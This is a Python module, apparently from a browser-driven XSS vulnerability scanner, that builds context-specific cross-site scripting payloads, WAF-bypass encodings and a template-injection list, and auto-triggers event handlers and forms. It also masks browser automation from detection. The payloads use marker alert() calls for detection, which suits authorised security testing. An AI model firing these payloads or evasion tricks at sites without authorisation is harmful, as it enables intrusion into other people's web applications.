from __future__ import annotations

import html as html_mod
import json
import uuid
import os
import re
import secrets
import subprocess
import threading
import time
import weakref
from urllib.parse import parse_qsl, quote, urlencode, urljoin, urlsplit, urlunsplit

from . import adapt, domtaint, memguard, params, pulse, rcache, runlog, transport

_MARK_CALL_RE = re.compile(
    r"(?:(?<=%[0-9A-Fa-f][0-9A-Fa-f])|\b)(alert|confirm|prompt)\s*"
    r"(\((?:[^()]|\([^()]*\))*\)|`[^`]*`)",
    re.IGNORECASE)


_CALL_NAME = (r"((?:\\u00[0-9A-Fa-f]{2}|%[0-9A-Fa-f]{2}|(?<=%[0-9A-Fa-f][0-9A-Fa-f])[acp]|\b[acp])"
              r"(?:lert|onfirm|rompt))")
_PCT_CALL_RE = re.compile(_CALL_NAME + r"%28.*?%29", re.IGNORECASE)
_TICK_CALL_RE = re.compile(_CALL_NAME + r"`[^`]*`", re.IGNORECASE)
_ESC_CALL_RE = re.compile(r"((?:\\u00[0-9A-Fa-f]{2}|&#[0-9]{2,3};)(?:lert|onfirm|rompt))"
                          r"\((?:[^()]|\([^()]*\))*\)", re.IGNORECASE)


_ENT_PAREN_RE = re.compile(r"\b((?:alert|confirm|prompt))&#40;.*?&#41;", re.IGNORECASE)
_ODD_CALL_RE = re.compile(r"((?:\b(?:alert|confirm|prompt)\?\.)|(?:\((?:alert|confirm|prompt)\)))"
                          r"\((?:[^()]|\([^()]*\))*\)", re.IGNORECASE)
_TIMEOUT_CALL_RE = re.compile(r"(setTimeout`(?:alert|confirm|prompt)\\x28).*?(\\x29`)")
_THROW_CALL_RE = re.compile(r"(onerror=(?:alert|confirm|prompt);throw)\+?[A-Za-z0-9]*")


def _styled_variants(p, m):
    out = []
    if _TIMEOUT_CALL_RE.search(p):
        out.append(_TIMEOUT_CALL_RE.sub(
            lambda mm: mm.group(1) + "/" + m + "/.source" + mm.group(2), p))
    if _THROW_CALL_RE.search(p):
        out.append(_THROW_CALL_RE.sub(lambda mm: mm.group(1) + "/" + m + "/.source", p))
    if _PCT_CALL_RE.search(p):
        out.append(_PCT_CALL_RE.sub(lambda mm: mm.group(1) + "%28/" + m + "/.source%29", p))
    if _TICK_CALL_RE.search(p):
        out.append(_TICK_CALL_RE.sub(lambda mm: mm.group(1) + "`" + m + "`", p))
    if _ESC_CALL_RE.search(p):
        out.append(_ESC_CALL_RE.sub(lambda mm: mm.group(1) + "(/" + m + "/.source)", p))
    if _ENT_PAREN_RE.search(p):
        out.append(_ENT_PAREN_RE.sub(
            lambda mm: mm.group(1) + "&#40;/" + m + "/.source&#41;", p))
    if _ODD_CALL_RE.search(p):
        out.append(_ODD_CALL_RE.sub(lambda mm: mm.group(1) + "(/" + m + "/.source)", p))
    return [v for v in out if v != p]


WAF_RUN_SWITCH = 5


def _bypass_candidates(cands, m, host):
    call = "alert(/%s/.source)" % m
    forms = ("alert`%s`" % m,
             "\\u0061lert(/%s/.source)" % m,
             "&#97;lert(/%s/.source)" % m,
             "top.onerror=alert;throw/%s/.source" % m,
             "setTimeout`alert\\x28/%s/.source\\x29`" % m,
             "alert%%28/%s/.source%%29" % m)
    out = []
    seen = set(cands)
    for p in [c for c in cands if call in c][:6]:
        for form in forms:
            if "%28" in form and not p.lower().lstrip().startswith("javascript:"):
                continue
            if form.startswith("&#") and not re.search(r"\bon[a-z]+\s*=", p, re.IGNORECASE):
                continue
            v = p.replace(call, form)
            if v not in seen:
                seen.add(v)
                out.append(v)
    order = sorted(range(len(out)), key=lambda i: (-adapt.score(host, adapt.family(out[i])), i))
    return [out[i] for i in order][:16]


def _marker_variants(working, m):
    out = []
    seen = set()
    repls = ["alert(/%s/.source)" % m, "alert('%s')" % m, SHORT_CALL]
    for p in working or []:
        for v in _styled_variants(p, m):
            if v not in seen:
                seen.add(v)
                out.append(v)
    for p in working or []:
        if not _MARK_CALL_RE.search(p):
            continue
        for repl in repls:
            v = _MARK_CALL_RE.sub(repl, p)
            if v not in seen:
                seen.add(v)
                out.append(v)
        if len(out) >= 24:
            break
    return out


SHORT_VAR = "xqm"
SHORT_CALL = "alert(%s)" % SHORT_VAR


def _swap_alert(p, fn):
    return re.sub(r"\balert(?=\s*[(`])", fn, p)


def new_marker() -> str:
    return "xq" + secrets.token_hex(5) + "qx"


def _payloads_for(context: str, m: str) -> list[str]:
    a = "alert('%s')" % m
    a2 = "alert(/%s/.source)" % m
    ent = "".join("&#%d;" % ord(c) for c in a)
    html = [
        '"><svg onload=%s>' % a,
        "'><svg onload=%s>" % a,
        '"><img src=x onerror=%s>' % a,
        "'><img src=x onerror=%s>" % a,
        "<svg onload=%s>" % a,
        "<img src=x onerror=%s>" % a,
        '"><body onload=%s>' % a,
        '"><details open ontoggle=%s>' % a,
        '"><script>%s</script>' % a,
        "<script>%s</script>" % a,
        '"><svg onload=%s>' % a2,
        "<svg onload=%s>" % a2,
        "<img src=x onerror=%s>" % a2,
        "<svg onload=%s//" % a2,
        "<img src=x onerror=%s//" % a2,
        '"><svg onload=%s//' % a2,
        "<img src=x onerror=%s>" % ent,
        '"><img src=x onerror=%s>' % ent,
        "<iframe src=javascript:%s>" % a2,
        '"><iframe src=javascript:%s>' % a2,
        "<svg onload=%s>" % SHORT_CALL,
        '"><svg onload=%s>' % SHORT_CALL,
        "<img src=x onerror=%s>" % SHORT_CALL,
    ]
    attribute = [
        '"><svg onload=%s>' % a,
        '" onmouseover=%s x="' % a,
        '" autofocus onfocus=%s x="' % a,
        '" onpointerover=%s x="' % a,
        "'><svg onload=%s>" % a,
        "' onmouseover=%s x='" % a,
        "' autofocus onfocus=%s x='" % a,
        '" onmouseover=%s x="' % a2,
        '"><svg onload=%s>' % a2,
        '" style=content-visibility:auto oncontentvisibilityautostatechange=%s x="' % a2,
        "' style=content-visibility:auto oncontentvisibilityautostatechange=%s x='" % a2,
        '" autofocus onfocus=%s x="' % a2,
        '" accesskey=x onclick=%s x="' % a2,
        "' accesskey=x onclick=%s x='" % a2,
    ]
    event_handler = [
        "'-%s-'" % a2,
        "');%s//" % a2,
        '"-%s-"' % a2,
        '");%s//' % a2,
        "&#39;-%s-&#39;" % a2,
        "&#39;);%s//" % a2,
        "&apos;-%s-&apos;" % a2,
        "&quot;-%s-&quot;" % a2,
        "1);%s//" % a2,
        "-%s-" % a2,
        '"><svg onload=%s>' % a2,
    ]
    attribute_unquoted = [
        " onmouseover=%s " % a,
        " autofocus onfocus=%s " % a,
        " src=x onerror=%s " % a,
        " accesskey=x onclick=%s " % a2,
    ]
    script = [
        "';%s//" % a,
        '";%s//' % a,
        "'-%s-'" % a,
        '"-%s-"' % a,
        "'};%s;//" % a,
        "</script><svg onload=%s>" % a,
        "\n%s//" % a,
        "\u2028%s//" % a,
        "*/%s//" % a,
        "*/%s/*" % a,
        "';%s//" % SHORT_CALL,
        "</script><svg onload=%s>" % SHORT_CALL,
    ]
    uri = [
        "javascript:%s" % a,
        "jAvAsCrIpt:%s" % a,
        '"><svg onload=%s>' % a,
        "javascript:%s" % a2,
        "data:text/javascript,%s" % a,
    ]
    comment = ["--><svg onload=%s>" % a, "--!><img src=x onerror=%s>" % a]
    rcdata = ["</textarea><svg onload=%s>" % a, "</title><img src=x onerror=%s>" % a,
              "</title><svg onload=%s>" % a, "</script><svg onload=%s>" % a,
              "</noscript><svg onload=%s>" % a, "</xmp><svg onload=%s>" % a,
              "</noembed><svg onload=%s>" % a, "</noframes><svg onload=%s>" % a,
              "</textarea><img src=x onerror=%s>" % a]
    style = ["</style><svg onload=%s>" % a, "</style><script>%s</script>" % a]
    csti = [
        "{{constructor.constructor('%s')()}}" % a2,
        "{{$on.constructor('%s')()}}" % a2,
        "{{_openBlock.constructor('%s')()}}" % a2,
        "${%s}" % a,
        "#{%s}" % a,
    ] + [p for p in domtaint.csti_payloads(m)[6:]]
    table = {
        "html": html,
        "json_reflection": html,
        "attribute": attribute,
        "event_handler": event_handler,
        "attribute_unquoted": attribute_unquoted,
        "script": script,
        "uri": uri,
        "comment": comment,
        "rcdata": rcdata,
        "style": style,
        "csti": csti,
        "template": csti,
        "srcdoc": html,
    }
    if context and context not in table and ("csti" in context.lower()
                                             or "template" in context.lower()):
        return csti
    return table.get(context, html)


def _finding_candidates(contexts, m: str, limit: int = 26) -> list[str]:
    order: list[str] = []
    for c in (list(contexts or []) + ["html", "attribute", "script", "uri"]):
        if c and c != "none" and c not in order:
            order.append(c)
    out: list[str] = []
    seen: set[str] = set()
    for c in order:
        for p in _payloads_for(c, m):
            if p not in seen:
                seen.add(p)
                out.append(p)
            if len(out) >= limit:
                return out
    return out


_JS_SINKS = ("eval(", "settimeout(", "setinterval(", "new function", ".src",
             ".href", "location.href", "location.assign", "location.replace",
             "document.write")


_URL_SINKS = (".src", ".href", "location.href", "location.assign", "location.replace",
              "window.open", "location", "javascript-uri", "setattribute", ".attr(")


def _dom_candidates(js_sink: bool, m: str, url_sink: bool = False) -> list[str]:
    a = "alert('%s')" % m
    ar = "alert(/%s/.source)" % m
    markup = [
        "<img src=x onerror=%s>" % ar,
        "<svg onload=%s>" % ar,
        "<img src=x onerror=%s>" % a,
        "<svg onload=%s>" % a,
    ]
    js = [ar, a, ";%s//" % a, "-%s-" % a]
    uri = ["javascript:%s" % ar, "javascript:%s" % a]
    if url_sink:
        return uri + markup + js
    return ((js + markup) if js_sink else (markup + js)) + uri


LITE_KINDS = 2
KEEP_PARAMS = 3


def _keep_targets(base, m):
    parts = urlsplit(base)
    try:
        pairs = parse_qsl(parts.query, keep_blank_values=True)
    except Exception:
        return []
    lead = "javascript:alert(/%s/.source)//" % m
    out = []
    for k, v in pairs:
        if not v or not ("/" in v or "." in v):
            continue
        tail = re.sub(r"^[a-zA-Z][a-zA-Z0-9+.-]*:/*", "", v).lstrip("/")
        new = [(a, (lead + tail) if a == k else b) for a, b in pairs]
        out.append((urlunsplit((parts.scheme, parts.netloc, parts.path,
                                urlencode(new, quote_via=quote), "")), k))
    return out
LITE_NOTE = ("calisma aninda izlemede kaynak sinke ulasmadi; sinirli kor deneme de "
             "calismadi, statik ipucu olarak kaldi")


def _lite_candidates(m):
    ar = "alert(/%s/.source)" % m
    return ["<img src=x onerror=%s>" % ar, ar, "javascript:%s" % ar]


HASH_SOURCES = ("location.hash", "location.href", "document.url", "document.documenturi")
SEARCH_SOURCES = ("location.search", "url.searchparams", "new urlsearchparams",
                  "location.href", "document.url")
NAME_SOURCES = ("window.name",)
MSG_SOURCES = ("postmessage", "onmessage")
COOKIE_SOURCES = ("document.cookie",)
STORAGE_SOURCES = ("localstorage", "sessionstorage")
COMMON_STORE_KEYS = ("xpars", "q", "search", "s", "redirect", "ref", "lang", "id",
                     "name", "msg", "data", "token", "next", "url", "returnurl",
                     "callback", "hash", "value")


def _dom_kinds(sources) -> list[str]:
    s = set(sources or [])
    out = []
    if s.intersection(HASH_SOURCES):
        out.append("hash")
    if s.intersection(SEARCH_SOURCES):
        out.append("search")
    if s.intersection(NAME_SOURCES):
        out.append("name")
    if s.intersection(MSG_SOURCES):
        out.append("message")
    if s.intersection(COOKIE_SOURCES):
        out.append("cookie")
    if s.intersection(STORAGE_SOURCES):
        out.append("storage")
    return out


_INIT_SCRIPT = r"""
(() => {
  window.__xd = window.__xd || [];
  const rec = (t, m) => {
    let og = '';
    try { og = String(self.origin); } catch(e){}
    try { window.__xd.push({type: t, message: String(m), phase: window.__xdphase || 'auto', o: og}); } catch(e){}
    try {
      const op = window.opener;
      if (op && op !== window && op.__xd) op.__xd.push({type: t, message: String(m), phase: op.__xdphase || 'auto'});
    } catch(e){}
  };
  try { window.__xdphase = 'auto'; } catch(e){}
  try {
    window.__xdt = 0;
    const st = window.setTimeout;
    window.setTimeout = function(h, d) {
      try {
        const ms = Number(d) || 0, now = performance.now();
        if (ms > 0 && ms <= 6000 && now < 2500) window.__xdt = Math.max(window.__xdt || 0, now + ms);
        if (ms > 0 && ms <= 3000 && window.__xdphase === 'interaction')
          window.__xdti = Math.max(window.__xdti || 0, now + ms);
      } catch(e){}
      return st.apply(this, arguments);
    };
  } catch(e){}
  ['alert','confirm','prompt'].forEach((fn) => {
    try { window[fn] = function(x){ rec(fn, x === undefined ? '' : x);
      return fn === 'confirm' ? true : (fn === 'prompt' ? '' : undefined); }; } catch(e){}
  });
  try {
    Object.defineProperty(window, 'onbeforeunload', {get(){return null;}, set(){}, configurable:true});
    const oa = EventTarget.prototype.addEventListener;
    EventTarget.prototype.addEventListener = function(t, f, o){
      const tl = String(t||'').toLowerCase();
      if (tl === 'beforeunload') return;
      if (tl === 'scroll') { try { window.__xdio = 1; } catch(e){} }
      return oa.call(this, t, f, o);
    };
  } catch(e){}
  try {
    const IO = window.IntersectionObserver;
    if (IO && !IO.__xd) {
      const ob = IO.prototype.observe;
      IO.prototype.observe = function(t){
        try { window.__xdio = 1; (window.__xdiot = window.__xdiot || []).push(t); } catch(e){}
        return ob.apply(this, arguments);
      };
      IO.__xd = 1;
    }
  } catch(e){}
  try { Object.defineProperty(navigator, 'webdriver', {get:()=>false, configurable:true}); } catch(e){}
  try { window.print = function(){}; } catch(e){}
})();
"""

_SCROLL_JS = r"""
async () => {
  const nap = (ms) => new Promise((r) => setTimeout(r, ms));
  const ts = (window.__xdiot || []).slice(0, 12);
  for (const t of ts) {
    try { t.scrollIntoView({block: 'center'}); } catch(e){}
    await nap(70);
  }
  const h = Math.max(document.documentElement ? document.documentElement.scrollHeight : 0,
                     document.body ? document.body.scrollHeight : 0);
  const step = Math.max(200, Math.floor(innerHeight * 0.8));
  let n = 0;
  for (let y = 0; y <= h && n < 10; y += step, n++) { scrollTo(0, y); await nap(50); }
  scrollTo(0, h);
  await nap(120);
}
"""
IMPORT_CALL_RE = re.compile(r"(?<![\w$.])import\s*\(\s*(?![\"'`)])")
IMPORT_NAMES = 4

_FORM_NEXT_JS = r"""
() => {
  const f = Array.from(document.forms).find((x) => x.elements.length);
  if (!f) return false;
  for (const el of Array.from(f.elements)) {
    if (!el.name || el.tagName === 'BUTTON') continue;
    if (el.type === 'checkbox' || el.type === 'radio') { if (el.required) el.checked = true; continue; }
    if (el.value) continue;
    el.value = el.type === 'email' ? 'okur@ornek.example'
      : el.type === 'tel' ? '5551234567'
      : el.type === 'url' ? 'https://ornek.example/'
      : el.type === 'date' ? '2026-01-15' : '1';
  }
  HTMLFormElement.prototype.submit.call(f);
  return true;
}
"""

_TRIGGER_JS = r"""
(mk) => {
  try { window.__xdphase = 'interaction'; } catch(e){}
  try {
    if (!window.__xdguard) {
      window.__xdguard = 1;
      const real = (h) => { h = (h || '').trim().toLowerCase();
        return h !== '' && h.indexOf('javascript:') !== 0 && h.charAt(0) !== '#'; };
      window.addEventListener('click', (e) => {
        try {
          const t = e.target;
          const a = t && t.closest ? t.closest('a[href],area[href]') : null;
          if (a && real(a.getAttribute('href') || a.getAttribute('xlink:href'))) e.preventDefault();
        } catch(x){}
      }, false);
      window.addEventListener('submit', (e) => {
        try {
          const f = e.target;
          const act = (f && f.getAttribute ? (f.getAttribute('action') || '') : '').trim().toLowerCase();
          const sb = e.submitter;
          const fa = (sb && sb.getAttribute ? (sb.getAttribute('formaction') || '') : '').trim().toLowerCase();
          if (act.indexOf('javascript:') !== 0 && fa.indexOf('javascript:') !== 0) e.preventDefault();
        } catch(x){}
      }, false);
    }
  } catch(e){}
  const DENY = /(delete|remove|destroy|logout|log out|log-out|sign ?out|unsubscribe|deactivate|cancel|purchase|checkout|\bbuy\b|\bpay\b|payment|transfer|submit|\bsend\b|approve|reject|\bsil\b|kald[iı]r|[çc][iı]k[iı][sş]|g[öo]nder|onayla|iptal|sat[iı]n al|[öo]deme)/i;
  const denied = (el) => {
    try {
      const t = [el.innerText || '', el.value || '', el.getAttribute('aria-label') || '',
                 el.getAttribute('title') || '', el.id || '', String(el.className || ''),
                 el.getAttribute('name') || ''].join(' ').slice(0, 300);
      return DENY.test(t);
    } catch(e) { return false; }
  };
  const o = {bubbles:true, cancelable:true, composed:true};
  const fire = (el, t) => { try { el.dispatchEvent(new Event(t, o)); } catch(e){} };
  const reachable = (el) => {
    try {
      const tn = (el.tagName || '').toLowerCase();
      if (tn === 'input' && (el.getAttribute('type') || '').toLowerCase() === 'hidden') return false;
      if (tn === 'svg' || el instanceof SVGElement) {
        const r0 = el.getBoundingClientRect ? el.getBoundingClientRect() : null;
        if (!r0 || (r0.width === 0 && r0.height === 0)) return false;
      }
      const rs = el.getClientRects ? el.getClientRects() : [];
      if (!rs || rs.length === 0) return false;
      const cs = getComputedStyle(el);
      if (cs.display === 'none' || cs.visibility === 'hidden' || cs.pointerEvents === 'none') return false;
      return true;
    } catch(e) { return false; }
  };
  const visit = (root) => {
    let els;
    try { els = Array.from(root.querySelectorAll('*')); } catch(e){ return; }
    for (const el of els) {
      if (!reachable(el)) {
        try {
          if (mk && el.hasAttribute && el.hasAttribute('accesskey')
              && (el.getAttribute('onclick') || '').indexOf(mk) >= 0
              && typeof el.click === 'function') el.click();
        } catch(e){}
        try { if (el.shadowRoot) visit(el.shadowRoot); } catch(e){}
        continue;
      }
      try { if (el.tagName === 'DETAILS') el.open = true; } catch(e){}
      try { if (el.hasAttribute && el.hasAttribute('hidden')) el.removeAttribute('hidden'); } catch(e){}
      const dn = denied(el);
      const names = el.getAttributeNames ? el.getAttributeNames() : [];
      for (const a of names) {
        if (a.length > 2 && a.slice(0,2).toLowerCase() === 'on') {
          const hv = el.getAttribute(a) || '';
          if (!dn || (mk && hv.indexOf(mk) >= 0)) fire(el, a.slice(2));
        }
      }
      try { if (typeof el.focus === 'function') el.focus(); } catch(e){}
      try {
        let navRisk = false;
        const tn2 = (el.tagName || '').toLowerCase();
        let host = null;
        try {
          host = el.closest ? el.closest('a[href],area[href],button,input[type=submit],input[type=image]') : null;
        } catch(e){}
        if (host && host !== el && denied(host)) {
          navRisk = true;
        } else if (tn2 === 'a' || tn2 === 'area') {
          const h = (el.getAttribute('href') || el.getAttribute('xlink:href') || '').trim().toLowerCase();
          navRisk = h !== '' && h.indexOf('javascript:') !== 0 && h.charAt(0) !== '#';
          if (!navRisk && !dn && typeof el.click !== 'function' && h.indexOf('javascript:') === 0)
            el.dispatchEvent(new MouseEvent('click', {bubbles:true, cancelable:true, view:window}));
        } else if (tn2 === 'button') {
          const ty = (el.getAttribute('type') || '').toLowerCase();
          navRisk = ty !== 'button' && !!el.form;
        } else if (tn2 === 'input') {
          const ty = (el.getAttribute('type') || '').toLowerCase();
          navRisk = (ty === 'submit' || ty === 'image' || ty === 'reset') && !!el.form;
        }
        if (!navRisk && !dn && typeof el.click === 'function') el.click();
        else if (!navRisk && !dn && tn2 === 'a' && (el instanceof SVGElement)) {
          const ah = (el.getAttribute('href') || el.getAttribute('xlink:href') || '').trim().toLowerCase();
          let av = '';
          try { av = el.href ? String(el.href.animVal || '') : ''; } catch(e){}
          if (ah.indexOf('javascript:') !== 0 && av.trim().toLowerCase().indexOf('javascript:') === 0)
            el.dispatchEvent(new MouseEvent('click', {bubbles:true, cancelable:true, view:window}));
        }
      } catch(e){}
      try {
        const tn = (el.tagName || '').toLowerCase();
        if ((tn === 'animate' || tn === 'set' || tn === 'animatetransform')
            && typeof el.beginElement === 'function') el.beginElement();
      } catch(e){}
      try { if (el.shadowRoot) visit(el.shadowRoot); } catch(e){}
    }
    try {
      const forms = root.querySelectorAll ? root.querySelectorAll('form') : [];
      for (const f of forms) {
        try {
          const btns = f.querySelectorAll('[formaction]');
          for (const b of btns) {
            try {
              const ba = (b.getAttribute('formaction') || '').trim().toLowerCase();
              if (ba.indexOf('javascript:') === 0) b.click();
            } catch(e){}
          }
          const fa = (f.getAttribute('action') || '').trim().toLowerCase();
          if (fa.indexOf('javascript:') === 0) { try { f.submit(); } catch(e){} }
          else if (!denied(f)) {
            try { f.dispatchEvent(new Event('submit', {bubbles:true, cancelable:true})); } catch(e){}
          }
        } catch(e){}
      }
    } catch(e){}
  };
  try { visit(document); } catch(e){}
}
"""

STORE_SAME_MAX = 3
MSG_SHAPE_HITS = 3
MSG_SHAPE_ORIGINS = 7
READ_METHODS = ("GET", "HEAD", "OPTIONS")
READ_ONLY = False
FRAME_PROBE_MS = 1200
NEW_CODE_PAGES = 5
_NG_SYMBOLS_JS = r"""
() => {
  try {
    const h = document.documentElement.outerHTML;
    const a = /startSymbol\(\s*['"]([^'"]{1,6})['"]/.exec(h);
    const b = /endSymbol\(\s*['"]([^'"]{1,6})['"]/.exec(h);
    return (a && b) ? [a[1], b[1]] : null;
  } catch (e) { return null; }
}
"""
_HASH_JS = ("() => { window.dispatchEvent(new HashChangeEvent('hashchange'));"
            " window.dispatchEvent(new PopStateEvent('popstate')); }")

_FORM_POST_JS = (
    "([a,n,v])=>{const f=document.createElement('form');f.method='POST';f.action=a;"
    "const i=document.createElement('input');i.name=n;i.value=v;f.appendChild(i);"
    "document.body.appendChild(f);f.submit();}")

_FORM_POST_MULTI_JS = (
    "([a,pairs])=>{const f=document.createElement('form');f.method='POST';f.action=a;"
    "for(const [n,v] of pairs){const i=document.createElement('input');"
    "i.name=n;i.value=v;f.appendChild(i);}"
    "document.body.appendChild(f);f.submit();}")

_FORM_FILE_JS = (
    "([a,pairs,fn,name])=>{const f=document.createElement('form');f.method='POST';"
    "f.action=a;f.enctype='multipart/form-data';"
    "for(const [n,v] of pairs){const i=document.createElement('input');"
    "i.name=n;i.value=v;f.appendChild(i);}"
    "const fi=document.createElement('input');fi.type='file';fi.name=fn;"
    "const dt=new DataTransfer();dt.items.add(new File(['xpars'],name,{type:'text/plain'}));"
    "fi.files=dt.files;f.appendChild(fi);document.body.appendChild(f);f.submit();}")

_FETCH_WRITE_JS = (
    "async ([u,b,ct])=>{try{const r=await fetch(u,{method:'POST',"
    "headers:{'Content-Type':ct},body:b});const rct=(r.headers.get('content-type')||'')"
    ".toLowerCase();const t=await r.text();"
    "if(rct&&rct.indexOf('html')<0&&rct.indexOf('svg')<0){window.__xpars_ct=rct;return;}"
    "document.open();document.write(t);document.close();}catch(e){}}")


def available() -> bool:
    try:
        import playwright.sync_api
        return True
    except Exception:
        return False


def _mk_handler(msgs):
    def handler(dialog):
        try:
            msgs.append(dialog.message)
        except Exception:
            pass
        try:
            dialog.dismiss()
        except Exception:
            pass
    return handler


class Engine:

    def __init__(self, timeout=8.0, headless=True, capture=False, storage_state=None,
                 auth_headers=None, dom_wait=2000, user_agent=None, extra_headers=None,
                 rps=0.0, block_media=True, stall_limit=None, stall_exit=None,
                 stall_hard=False, cache=True):
        self.dom_wait = dom_wait
        if isinstance(cache, rcache.ResCache):
            self._rcache = cache
        else:
            self._rcache = rcache.ResCache() if cache else None
        self.stall_limit = stall_limit or max(60.0, timeout * 6)
        self.stall_exit = stall_exit
        self.stall_hard = stall_hard
        self._kill_t = 0.0
        self._label = None
        self._tag = "xpars" + secrets.token_hex(6)
        self._tick = None
        self._pop_pages = []
        self._read_only = False
        self._fr_ok = weakref.WeakKeyDictionary()
        self._pp_seen = {}
        self._atk_bodies = {}
        self._gadget_cache = {}
        self._hdr_second = 0
        self._opaque = []
        self._csp_seen = []
        self._struct = {}
        self.n_dead_frames = 0
        self.n_write_blocked = 0
        self._store_seen = {}
        self._store_info = None
        self._making = False
        self.n_popup_blocked = 0
        self._killed = False
        self._lost = False
        self._stop = threading.Event()
        self.user_agent = user_agent
        self.min_gap = (1.0 / rps) if rps and rps > 0 else 0.0
        self._last_nav = 0.0
        self.block_media = block_media
        self._gmark = None
        self._status = []
        self._phase = {}
        self.timeout = timeout
        self.headless = headless
        self.capture = capture
        self.storage_state = storage_state
        self.auth_headers = {**(extra_headers or {}), **(auth_headers or {})}
        self._shot = None
        self._pw = None
        self.browser = None
        self.ctx = None
        self._crashed = False

    def __enter__(self):
        self._pw = start_playwright()
        self.browser = self._pw.chromium.launch(
            headless=self.headless,
            args=["--no-sandbox", "--disable-dev-shm-usage", "--disable-gpu",
                  "--disable-blink-features=AutomationControlled",
                  "--disable-background-timer-throttling",
                  "--disable-renderer-backgrounding",
                  "--xpars-tag=" + self._tag],
        )
        threading.Thread(target=self._watch, daemon=True).start()
        kw = {"ignore_https_errors": True, "locale": BROWSER_LOCALE}
        if self.user_agent:
            kw["user_agent"] = self.user_agent
        if self.storage_state is not None:
            kw["storage_state"] = self.storage_state
        self.ctx = self.browser.new_context(**kw)
        if True:
            try:
                self.ctx.route("**/*", self._media_route)
            except Exception:
                pass
        if self._rcache is not None:
            try:
                self._rcache.attach(self.ctx)
            except Exception:
                pass
        try:
            self.ctx.route(domtaint.ATTACKER_ANY_RE, self._attacker_route)
        except Exception:
            pass
        try:
            self.ctx.on("page", self._on_ctx_page)
        except Exception:
            pass
        self.ctx.set_default_navigation_timeout(int(self.timeout * 1000))
        self.ctx.set_default_timeout(int(self.timeout * 1000))
        if self.auth_headers:
            try:
                self.ctx.set_extra_http_headers(dict(self.auth_headers))
            except Exception:
                pass
        self.ctx.add_init_script(_INIT_SCRIPT)
        return self

    def _attacker_route(self, route):
        try:
            am = domtaint.ATTACKER_JS_RE.match(route.request.url or "")
            shaped = self._atk_bodies.get(am.group(1)) if am else None
            if shaped and route.request.resource_type in ("fetch", "xhr"):
                route.fulfill(status=200, content_type=shaped[0], body=shaped[1],
                              headers={"Access-Control-Allow-Origin": "*"})
                return
            got = domtaint.attacker_js(route.request.url, route.request.resource_type)
            if got:
                route.fulfill(status=200, content_type=got[0], body=got[1],
                              headers={"Access-Control-Allow-Origin": "*"})
                return
        except Exception:
            pass
        try:
            route.abort()
        except Exception:
            pass

    def _media_route(self, route):
        try:
            rq = route.request
            if self.block_media and rq.resource_type in ("image", "media", "font") \
                    and not rq.url.startswith("data:"):
                route.abort()
                return
            if (self._read_only or READ_ONLY) and rq.method not in READ_METHODS:
                self.n_write_blocked += 1
                route.abort()
                return
            if rq.url.startswith("http") and rq.is_navigation_request():
                try:
                    owner = rq.frame.page
                except Exception:
                    owner = None
                if owner is None or owner in self._pop_pages:
                    self.n_popup_blocked += 1
                    route.abort()
                    return
                if self.min_gap:
                    self._pace()
            if self._rcache is not None and self._rcache.serve(route):
                return
        except Exception:
            pass
        try:
            route.fallback()
        except Exception:
            try:
                route.continue_()
            except Exception:
                pass

    def _trigger(self, page, arg, wait):
        prev = self._read_only
        self._read_only = True
        try:
            for fr in self._live(page.frames):
                try:
                    fr.evaluate(_TRIGGER_JS, arg)
                except Exception as e:
                    if _lost_error(e):
                        raise
            try:
                page.wait_for_timeout(wait)
            except Exception as e:
                if _lost_error(e):
                    raise
        finally:
            self._read_only = prev

    def _as_stranger(self, fn):
        saved = None
        try:
            saved = self.ctx.cookies()
            self.ctx.clear_cookies()
        except Exception:
            saved = None
        try:
            return fn()
        finally:
            if saved:
                try:
                    self.ctx.clear_cookies()
                    self.ctx.add_cookies(saved)
                except Exception:
                    pass

    def _pace(self):
        if not self.min_gap:
            return
        gap = time.monotonic() - self._last_nav
        if gap < self.min_gap:
            time.sleep(self.min_gap - gap)
        self._last_nav = time.monotonic()

    def begin(self, label=None):
        self._label = label
        self._crashed = False
        self._tick = time.monotonic()
        pulse.beat()

    def crashed(self, err=None):
        if self._killed:
            return False
        if self._crashed or _crash_error(err):
            return True
        try:
            return not self.browser.is_connected()
        except Exception:
            return True

    def end(self):
        self._tick = None

    def lost(self):
        return self._lost or _driver_gone(self._pw)

    def alive(self):
        try:
            return not self._killed and not self.lost() and self.browser.is_connected()
        except Exception:
            return False

    def _watch(self):
        while not self._stop.wait(2.0):
            t = self._tick
            if self._killed:
                if t is not None and self.stall_exit and \
                        time.monotonic() - self._kill_t > 30:
                    self.stall_exit(self._label)
                continue
            if t is None:
                continue
            idle = time.monotonic() - t
            if idle > self.stall_limit:
                self._killed = True
                self._kill_t = time.monotonic()
                runlog.get().error("tarayici-takildi",
                                   RuntimeError("%d sn ilerleme yok" % int(idle)),
                                   sayfa=self._label)
                if self.stall_exit and self.stall_hard:
                    self.stall_exit(self._label)
                _kill_tagged(self._tag)

    def _new_page(self):
        if self._tick is not None:
            self._tick = time.monotonic()
        pulse.beat()
        self._sweep_popups()
        self._making = True
        try:
            page = self.ctx.new_page()
        finally:
            self._making = False
        runlog.get().watch_page(page)
        try:
            page.on("crash", self._on_crash)
        except Exception:
            pass
        if self._gmark:
            try:
                page.add_init_script("window.%s=%s;" % (SHORT_VAR, json.dumps(self._gmark)))
            except Exception:
                pass
        return page

    def _on_ctx_page(self, page):
        if not getattr(self, "_making", False):
            self._pop_pages.append(page)

    def _live(self, frames):
        memo = self._fr_ok
        out = []
        for fr in frames:
            ok = memo.get(fr)
            if ok is None or (ok is False and fr.parent_frame is None):
                try:
                    fr.wait_for_function("1", timeout=FRAME_PROBE_MS)
                    ok = True
                except Exception as e:
                    if _lost_error(e):
                        raise
                    ok = False
                    self.n_dead_frames += 1
                if self._tick is not None:
                    self._tick = time.monotonic()
                try:
                    memo[fr] = ok
                except Exception:
                    pass
            if ok:
                out.append(fr)
        return out

    def _sweep_popups(self, keep=()):
        left = []
        for pp in self._pop_pages:
            if pp in keep:
                left.append(pp)
                continue
            try:
                pp.close()
            except Exception:
                pass
        self._pop_pages[:] = left

    def _on_crash(self, *_):
        self._crashed = True

    def _scroll_through(self, page):
        try:
            if not page.evaluate("() => !!window.__xdio"):
                return False
            page.evaluate(_SCROLL_JS)
        except Exception:
            return False
        return True

    def _extend_wait(self, page, var, cap):
        try:
            left = float(page.evaluate("() => (window.%s || 0) - performance.now()" % var) or 0)
        except Exception:
            return 0
        if left <= 0:
            return 0
        extra = int(min(left + 250, cap))
        if extra > 0:
            page.wait_for_timeout(extra)
        return extra

    def __exit__(self, *exc):
        if self.lost():
            self._lost = True
            _kill_tagged(self._tag)
            _kill_pids([p for p in (_driver_pid(self._pw),) if p])
            self._stop.set()
            return
